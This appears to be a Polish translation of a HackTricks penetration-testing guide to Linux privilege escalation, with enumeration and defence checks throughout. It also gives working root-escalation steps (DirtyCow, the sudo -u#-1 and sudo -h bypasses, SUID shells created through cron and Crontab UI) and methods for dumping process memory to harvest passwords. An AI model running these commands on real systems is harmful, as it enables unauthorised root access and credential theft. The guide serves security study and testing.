# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Eskalacja uprawnień w Linuksie

{{#include ../../../banners/hacktricks-training.md}}

Aby uzyskać szerszy kontekst i poznać historyczne metody enumeracji, porównaj zasoby g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation i linux-private-i wymienione w źródłach.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Informacje o systemie

### <span class="translation-source-anchor" id="os-info"></span>Informacje o systemie operacyjnym

Zacznijmy od poznania uruchomionego systemu operacyjnego

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Ścieżka

Jeśli **masz uprawnienia do zapisu w dowolnym folderze znajdującym się w zmiennej `PATH`** , możesz przejąć kontrolę nad niektórymi bibliotekami lub plikami binarnymi:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Informacje o zmiennych środowiskowych

Czy w zmiennych środowiskowych znajdują się interesujące informacje, hasła lub klucze API?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Luki w jądrze

Sprawdź wersję jądra i poszukaj dostępnych exploitów, które można wykorzystać do eskalacji uprawnień

[Sekcja Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) zawiera przypadki lokalnej eskalacji uprawnień i odnośniki do bardziej szczegółowych opracowań dotyczących jądra Linuksa w dziale Binary Exploitation. Przed przetestowaniem opisanego przypadku zweryfikuj, czy dotyczy on danej kompilacji i konfiguracji.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Tutaj znajdziesz listę podatnych jąder oraz już **skompilowane exploity** : [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) oraz [exploity z Exploit-DB](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Inne strony, na których można znaleźć **skompilowane exploity**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Aby wyodrębnić z tej strony wszystkie podatne wersje jądra, możesz użyć:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Narzędzia, które mogą pomóc w wyszukiwaniu exploitów na jądro:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (uruchom w SYSTEMIE OFIARY; sprawdza exploity tylko dla jądra w wersji 2.x)

Zawsze **wyszukaj wersję jądra w Google** — być może jest ona wymieniona w opisie exploita, co pozwoli upewnić się, że exploit zadziała.

Dodatkowe techniki wykorzystujące luki w jądrze:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Eskalacja uprawnień w Linuksie — jądro Linuksa w wersji ≤ 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Wersja sudo

Na podstawie podatnych wersji sudo wymienionych w:

```bash
searchsploit sudo
```

Możesz sprawdzić, czy dana wersja sudo jest podatna na zagrożenia, używając tego polecenia grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### sudo < 1.9.17p1

Upstreamowe wersje sudo **od 1.9.14 do 1.9.17** umożliwiają nieuprzywilejowanym użytkownikom lokalnym uzyskanie uprawnień roota za pomocą opcji `--chroot`, gdy sudo wczytuje plik `/etc/nsswitch.conf` z katalogu kontrolowanego przez użytkownika; poprawkę wprowadzono w upstreamowej wersji **1.9.17p1**. Sprawdź każdy plik wykonywalny sudo z ustawionym bitem setuid roota w odpowiednich ścieżkach, ponieważ `sudo -V` podaje wersję tylko pliku binarnego wybranego przez `PATH`. Pakiety dystrybucji mogą zawierać poprawkę przeniesioną z nowszej wersji bez zmiany numeru wersji upstream, dlatego sprawdź również status pakietu dostawcy. Zobacz [komunikat opiekuna sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Oto [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) pozwalający wykorzystać tę [lukę w zabezpieczeniach](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Przed uruchomieniem exploita upewnij się, że Twoja wersja `sudo` jest podatna na zagrożenia i obsługuje funkcję `chroot`.  

Więcej informacji znajdziesz w oryginalnym [komunikacie o luce w zabezpieczeniach](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Obejście reguł sudo opartych na nazwie hosta (CVE-2025-32462)

Upstreamowe wersje sudo **od 1.8.8 do 1.9.17** mogą oceniać reguły sudoers oparte na nazwie hosta, używając **nazwy hosta podanej przez użytkownika** z `sudo -h <host>` zamiast **rzeczywistej nazwy hosta**; poprawkę wprowadzono w upstreamowej wersji **1.9.17p1**. Użytkownik nadal musi mieć pasujący wpis sudoers na wybranym hoście. Sprawdź poprawki przeniesione przez dostawcę, alternatywne pliki binarne sudo oraz lokalną politykę. Zobacz [komunikat opiekuna sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Podatna wersja sudo
- Reguły sudoers dotyczące konkretnych hostów (host nie jest bieżącą nazwą hosta ani `ALL`)

Przykładowy wzorzec sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Wykorzystaj lukę, podszywając się pod dozwolony host:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Jeśli rozwiązywanie wybranej nazwy się zawiesza, sprawdź, jak ta nazwa jest rozwiązywana na hoście. Sam fakt, że nazwa pojawia się w dzienniku lub pliku konfiguracyjnym, nie oznacza, że można ją rozwiązać, a zmiana pliku `/etc/hosts` zwykle wymaga uprzywilejowanego dostępu do zapisu.

#### sudo < v1.8.28

To [obejście ograniczenia UID w Runas w wersji upstream](https://ubuntu.com/security/CVE-2019-14287) wymaga aktywnej reguły sudo zezwalającej na uruchomienie polecenia jako użytkownik `ALL`, z wyjątkiem roota, na przykład `(ALL, !root) /bin/bash`. Wywołujący musi mieć również prawo do użycia tej reguły, w tym spełnić ewentualny wymóg uwierzytelnienia. Sprawdź komunikat dotyczący zainstalowanego pakietu: dostawcy przenieśli poprawkę do wydań, których wyświetlana wersja upstream nadal jest niższa niż 1.8.28. Sama reguła `!root` lub stara wersja nie potwierdza podatności. Nie testuj uprzywilejowanego polecenia podczas pasywnego rozpoznania.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Weryfikacja sygnatury dmesg nie powiodła się

Sprawdź **maszynę smasher2 na HTB** , aby zobaczyć **przykład** wykorzystania tej luki

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Dalsza enumeracja systemu

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Sprawdź możliwe zabezpieczenia

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Ucieczka z kontenera

Jeśli jesteś wewnątrz kontenera, zacznij od poniższej sekcji dotyczącej bezpieczeństwa kontenerów, a następnie przejdź do stron opisujących nadużycia specyficzne dla danego środowiska uruchomieniowego:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Dyski

Sprawdź **co jest zamontowane, a co odmontowane**, gdzie i dlaczego. Jeśli coś jest odmontowane, możesz spróbować to zamontować i poszukać prywatnych informacji

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Przydatne oprogramowanie

Sprawdź dostępne przydatne pliki binarne

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Sprawdź też, czy **zainstalowano jakiś kompilator**. Może się przydać, jeśli musisz użyć exploita na jądro, ponieważ zaleca się skompilowanie go na maszynie, na której zamierzasz go użyć (lub podobnej)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Zainstalowane podatne oprogramowanie

Sprawdź **wersje zainstalowanych pakietów i usług**. Być może zainstalowano starą wersję Nagiosa (na przykład), którą można wykorzystać do eskalacji uprawnień…\
Zaleca się ręczne sprawdzenie wersji najbardziej podejrzanego zainstalowanego oprogramowania.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Jeśli masz dostęp SSH do maszyny, możesz również użyć **OpenVAS** , aby sprawdzić, czy zainstalowane na niej oprogramowanie jest przestarzałe i podatne na ataki.

> [!NOTE] > _Pamiętaj, że te polecenia wyświetlą mnóstwo informacji, z których większość będzie bezużyteczna. Dlatego zaleca się użycie aplikacji takich jak OpenVAS lub podobnych, które sprawdzą, czy wersje zainstalowanego oprogramowania są podatne na znane exploity_

## <span class="translation-source-anchor" id="processes"></span>Procesy

Sprawdź, **jakie procesy** są uruchomione i czy któryś z nich ma **większe uprawnienia, niż powinien** (może Tomcat jest uruchomiony jako root?)

```bash
ps aux
ps -ef
top -n 1
```

Zawsze sprawdzaj, czy nie działają [**debuggery Electron/CEF/Chromium** — możesz je wykorzystać do eskalacji uprawnień](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** wykrywa je, sprawdzając parametr `--inspect` w wierszu poleceń procesu.\
Sprawdź też **swoje uprawnienia do plików binarnych procesów** — może uda ci się coś nadpisać.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Łańcuchy procesów nadrzędnych i potomnych między użytkownikami

Proces potomny działający jako **inny użytkownik** niż jego proces nadrzędny nie jest automatycznie złośliwy, ale stanowi użyteczny **sygnał do wstępnej analizy**. Niektóre zmiany są spodziewane (`root` uruchamiający usługę jako użytkownik usługi, menedżery logowania tworzące procesy sesji), ale nietypowe łańcuchy mogą ujawnić opakowujące skrypty, narzędzia pomocnicze do debugowania, mechanizmy utrwalania dostępu lub słabe granice zaufania w środowisku uruchomieniowym.

Szybki przegląd:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Jeśli znajdziesz zaskakujący łańcuch, sprawdź wiersz poleceń procesu nadrzędnego oraz wszystkie pliki wpływające na jego działanie (`config`, `EnvironmentFile`, skrypty pomocnicze, katalog roboczy, zapisywalne argumenty). W kilku rzeczywistych przypadkach eskalacji uprawnień sam proces potomny nie był zapisywalny, ale zapisywalna **konfiguracja kontrolowana przez proces nadrzędny** lub łańcuch skryptów pomocniczych już tak.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Usunięte pliki wykonywalne i otwarte pliki usunięte z systemu

Artefakty środowiska uruchomieniowego często pozostają dostępne **po usunięciu**. Jest to przydatne zarówno przy eskalacji uprawnień, jak i odzyskiwaniu dowodów z procesu, który nadal ma otwarte poufne pliki.

Sprawdź, czy nie ma usuniętych plików wykonywalnych:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Jeśli `/proc/<PID>/exe` wskazuje na `(deleted)`, proces nadal uruchamia stary obraz pliku binarnego znajdujący się w pamięci. To mocny sygnał, by przeprowadzić analizę, ponieważ:

- usunięty plik wykonywalny może zawierać interesujące ciągi znaków lub dane uwierzytelniające
- działający proces może nadal udostępniać przydatne deskryptory plików
- usunięty uprzywilejowany plik binarny może wskazywać na niedawne manipulacje lub próbę zatarcia śladów

Zbierz informacje o otwartych plikach usuniętych z systemu dla wszystkich procesów:

```bash
lsof +L1
```

Jeśli znajdziesz interesujący deskryptor, odzyskaj plik bezpośrednio:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Jest to szczególnie przydatne, gdy proces nadal ma otwarty usunięty plik z danymi poufnymi, skrypt, eksport bazy danych lub plik z flagą.

### <span class="translation-source-anchor" id="process-monitoring"></span>Monitorowanie procesów

Do monitorowania procesów możesz użyć narzędzi takich jak [**pspy**](https://github.com/DominicBreuker/pspy). Mogą one być bardzo przydatne do wykrywania podatnych procesów uruchamianych często lub po spełnieniu określonych warunków.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon w systemie Linux uruchomiony przez sudo

[ProcMon dla systemu Linux](https://github.com/microsoft/ProcMon-for-Linux) może śledzić wybrane procesy i wywołania systemowe oraz zapisywać ślad w bazie SQLite. Jeśli `sudo -l` zezwala na uruchamianie polecenia `procmon` z nieograniczonymi uprawnieniami roota, rozważ, czy mogłoby ono przechwytywać dane wejściowe lub wyjściowe procesu innego użytkownika. To uprawnienie jest jedynie wskazówką do dalszej analizy: znaczenie mają obsługa śledzenia, obowiązująca polityka oraz aktywność odpowiedniego procesu. Pliki śladów mogą zawierać dane poufne, dlatego dokładnie sprawdzaj autoryzowane eksporty i unikaj zbierania danych o niepowiązanych procesach.

### <span class="translation-source-anchor" id="process-memory"></span>Pamięć procesu

Niektóre usługi serwera zapisują **dane uwierzytelniające w pamięci w postaci jawnego tekstu**.\
Zazwyczaj do odczytania pamięci procesów należących do innych użytkowników potrzebne są **uprawnienia roota** , dlatego jest to zwykle bardziej przydatne, gdy masz już uprawnienia roota i chcesz znaleźć więcej danych uwierzytelniających.\
Pamiętaj jednak, że **jako zwykły użytkownik możesz odczytywać pamięć procesów, które należą do ciebie**.

> [!WARNING]
> Pamiętaj, że obecnie większość maszyn **domyślnie nie zezwala na ptrace** , co oznacza, że nie możesz zrzucać pamięci innych procesów należących do twojego nieuprzywilejowanego użytkownika.
>
> Plik _**/proc/sys/kernel/yama/ptrace_scope**_ kontroluje dostępność ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: można debugować wszystkie procesy, o ile mają ten sam UID. Tak właśnie klasycznie działało ptrace.
> - **kernel.yama.ptrace_scope = 1**: można debugować tylko proces nadrzędny.
> - **kernel.yama.ptrace_scope = 2**: z ptrace może korzystać tylko administrator, ponieważ wymagane są uprawnienia CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: nie można śledzić żadnych procesów za pomocą ptrace. Po ustawieniu tej wartości ponowne uruchomienie systemu jest konieczne, aby znów włączyć ptrace.

Proces z tym samym UID, który na krótko odblokowuje sejf na hasła, może stanowić odrębną granicę ochrony danych uwierzytelniających. Jeśli śledzenie jest dozwolone, aktywny, zrzucalny proces może ujawnić hasło do sejfu poprzez wywołania systemowe związane z wprowadzaniem danych lub pamięć, mimo że zaszyfrowany plik sejfu pozostaje chroniony. `ptrace_scope=0` to tylko jeden z warunków: znaczenie mają również zgodność danych uwierzytelniających, możliwość zrzutu pamięci procesu docelowego, inne moduły zabezpieczeń Linuksa oraz czas życia procesu. Użycie wpisu z sejfu do zalogowania się jako root w systemie Unix wymaga osobnego sprawdzenia, czy dane uwierzytelniające są ponownie wykorzystywane. Rutynowe rozpoznanie powinno wskazywać zasady oraz ścieżki do potencjalnych procesów lub sejfów, a nie przechwytywać wprowadzanych danych ani wyświetlać sekretów. Zobacz [dokumentację Yama w jądrze](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) oraz [kontrole dostępu ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Jeśli masz dostęp do pamięci usługi FTP (na przykład), możesz pobrać stertę i przeszukać ją pod kątem danych uwierzytelniających.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Skrypt GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps i /proc/$pid/mem

Dla danego identyfikatora procesu **maps pokazuje sposób odwzorowania pamięci w wirtualnej przestrzeni adresowej tego procesu** ; pokazuje również **uprawnienia każdego odwzorowanego obszaru**. Pseudo-plik **mem** **udostępnia samą pamięć procesu**. Z pliku **maps** wiemy, które **obszary pamięci są czytelne** , oraz znamy ich przesunięcia. Używamy tych informacji, aby **przejść do odpowiednich miejsc w pliku mem i zrzucić wszystkie czytelne obszary** do pliku.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` zapewnia dostęp do **fizycznej** pamięci systemu, a nie do pamięci wirtualnej. Do wirtualnej przestrzeni adresowej jądra można uzyskać dostęp za pomocą /dev/kmem.\
Zazwyczaj `/dev/mem` może odczytywać tylko użytkownik **root** oraz grupa **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump dla systemu Linux

ProcDump to przeniesiona na system Linux wersja klasycznego narzędzia ProcDump z pakietu narzędzi Sysinternals dla systemu Windows. Pobierz ją z [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Narzędzia

Aby zrzucić pamięć procesu, możesz użyć:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Możesz ręcznie usunąć wymóg uprawnień roota i zrzucić pamięć procesu, którego jesteś właścicielem
- Skrypt A.5 z [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (wymagane uprawnienia roota)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Dane uwierzytelniające w pamięci procesu

#### <span class="translation-source-anchor" id="manual-example"></span>Przykład ręczny

Jeśli okaże się, że proces uwierzytelniający jest uruchomiony:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Możesz zrzucić pamięć procesu (zobacz wcześniejsze sekcje, aby poznać różne sposoby zrzucania pamięci procesu) i wyszukać w niej dane uwierzytelniające:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Narzędzie [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) **wykrada dane uwierzytelniające w postaci jawnego tekstu z pamięci** oraz z niektórych **znanych plików**. Do prawidłowego działania wymaga uprawnień roota.

| Funkcja                                           | Nazwa procesu         |
| ------------------------------------------------- | -------------------- |
| Hasło GDM (pulpit Kali, pulpit Debian)       | gdm-password         |
| Brelok Gnome (pulpit Ubuntu, pulpit ArchLinux) | gnome-keyring-daemon |
| LightDM (pulpit Ubuntu)                          | lightdm              |
| VSFTPd (aktywne połączenia FTP)                   | vsftpd               |
| Apache2 (aktywne sesje HTTP Basic Auth)         | apache2              |
| OpenSSH (aktywne sesje SSH – użycie sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Wyrażenia regularne do wyszukiwania/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Zaplanowane zadania/zadania cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Interfejs Crontab UI (alseambusher) uruchomiony jako root – eskalacja uprawnień przez harmonogram oparty na przeglądarce

Jeśli internetowy panel „Crontab UI” (alseambusher/crontab-ui) działa jako root i nasłuchuje wyłącznie na interfejsie loopback, nadal można uzyskać do niego dostęp przez lokalne przekierowanie portu SSH i utworzyć uprzywilejowane zadanie, aby eskalować uprawnienia.<sup>[[1]](#references)[[4]](#references)</sup>

Typowy łańcuch
- Wykryj port dostępny wyłącznie przez loopback (np. 127.0.0.1:8000) i obszar Basic Auth za pomocą `ss -ntlp` / `curl -v localhost:8000`
- Znajdź dane uwierzytelniające w artefaktach operacyjnych:
  - Kopie zapasowe/skrypty zawierające `zip -P <password>`
  - jednostka systemd ujawniająca `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Utwórz tunel i zaloguj się:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Utwórz zadanie z wysokimi uprawnieniami i uruchom je natychmiast (tworzy powłokę SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Użyj go:
```bash
/tmp/rootshell -p   # root shell
```

Zabezpieczenia
- Nie uruchamiaj Crontab UI jako root; użyj dedykowanego użytkownika z minimalnymi uprawnieniami
- Nasłuchuj na localhost i dodatkowo ogranicz dostęp za pomocą zapory sieciowej/VPN; nie używaj ponownie haseł
- Unikaj umieszczania sekretów w plikach jednostek; korzystaj z magazynów sekretów lub pliku EnvironmentFile dostępnego tylko dla roota
- Włącz audytowanie/rejestrowanie wykonań zadań uruchamianych na żądanie

Sprawdź, czy któreś zaplanowane zadanie jest podatne na atak. Może da się wykorzystać skrypt uruchamiany przez roota (podatność związana z symbolami wieloznacznymi? Możliwość modyfikacji plików używanych przez roota? Użycie dowiązań symbolicznych? Utworzenie określonych plików w katalogu używanym przez roota?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Jeśli używany jest `run-parts`, sprawdź, które nazwy zostaną rzeczywiście wykonane:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Pozwala to uniknąć fałszywych alarmów. Zapisywalny katalog zadań okresowych jest przydatny tylko wtedy, gdy nazwa pliku z ładunkiem spełnia lokalne reguły `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Ścieżka crona

Na przykład w pliku _/etc/crontab_ można znaleźć PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Zwróć uwagę, że użytkownik „user” ma uprawnienia do zapisu w katalogu /home/user_)

Jeśli użytkownik root próbuje w tym pliku crontab wykonać jakieś polecenie lub skrypt bez ustawiania ścieżki. Na przykład: _\* \* \* \* root overwrite.sh_\
Wtedy możesz uzyskać powłokę roota, używając:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron: użycie skryptu z symbolem wieloznacznym (wstrzyknięcie przez symbol wieloznaczny)

Jeśli skrypt uruchamiany przez roota zawiera „\*” wewnątrz polecenia, możesz to wykorzystać, by wywołać nieoczekiwane skutki (np. eskalację uprawnień). Przykład:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Jeśli przed symbolem wieloznacznym znajduje się ścieżka, na przykład** _**/some/path/\***_ **, nie jest podatny (nawet** _./\*_ **nie jest).**

Więcej sposobów wykorzystania symboli wieloznacznych znajdziesz na następującej stronie:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Wstrzyknięcie w rozwijanie arytmetyczne Bash w parserach dzienników crona

Arytmetyka Basha może interpretować niezaufany tekst jako wyrażenie. W podatnych kontekstach Basha indeks tablicy wewnątrz takiego wyrażenia może spowodować wykonanie podstawienia polecenia. Jeśli uprzywilejowany cron/parser umieści kontrolowany przez atakującego tekst z dziennika w takim porównaniu arytmetycznym, podstawienie może zostać wykonane z tożsamością parsera.<sup>[[22]](#references)</sup> Zależy to od dokładnego wyrażenia Bash i jego wersji; samotny ciąg `$(...)0` w rozwiniętej zmiennej nie jest sam w sobie wiarygodnym dowodem ponownej ewaluacji.

Dane wejściowe mogą również pochodzić z metadanych pliku lub innego pola odczytywanego z lokalizacji zapisywalnej przez użytkownika. Na przykład uprzywilejowany skrypt czyszczący, który odczytuje tag obrazu `Producer` i porównuje go z wartością `[[ "$producer" -eq "expected" ]]`, wykonuje porównanie arytmetyczne, mimo że zmienna jest ujęta w cudzysłów. Ustal tożsamość, z jaką zaplanowano uruchomienie, pliki, z których może pochodzić tag, wszelkie przekształcenia wykonywane przed porównaniem oraz dokładne zachowanie Basha. W przypadku etykiet tekstowych używaj porównania ciągów; w przypadku liczb przed obliczeniami sprawdzaj, czy dane wejściowe zawierają wyłącznie cyfry dziesiętne. Zobacz [zasady arytmetyki Basha](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Typowy podatny wzorzec:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Bezpieczna lokalna sonda sprawdzająca działanie mechanizmu indeksu tablicy (bez procesu uprzywilejowanego i zmian plików):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

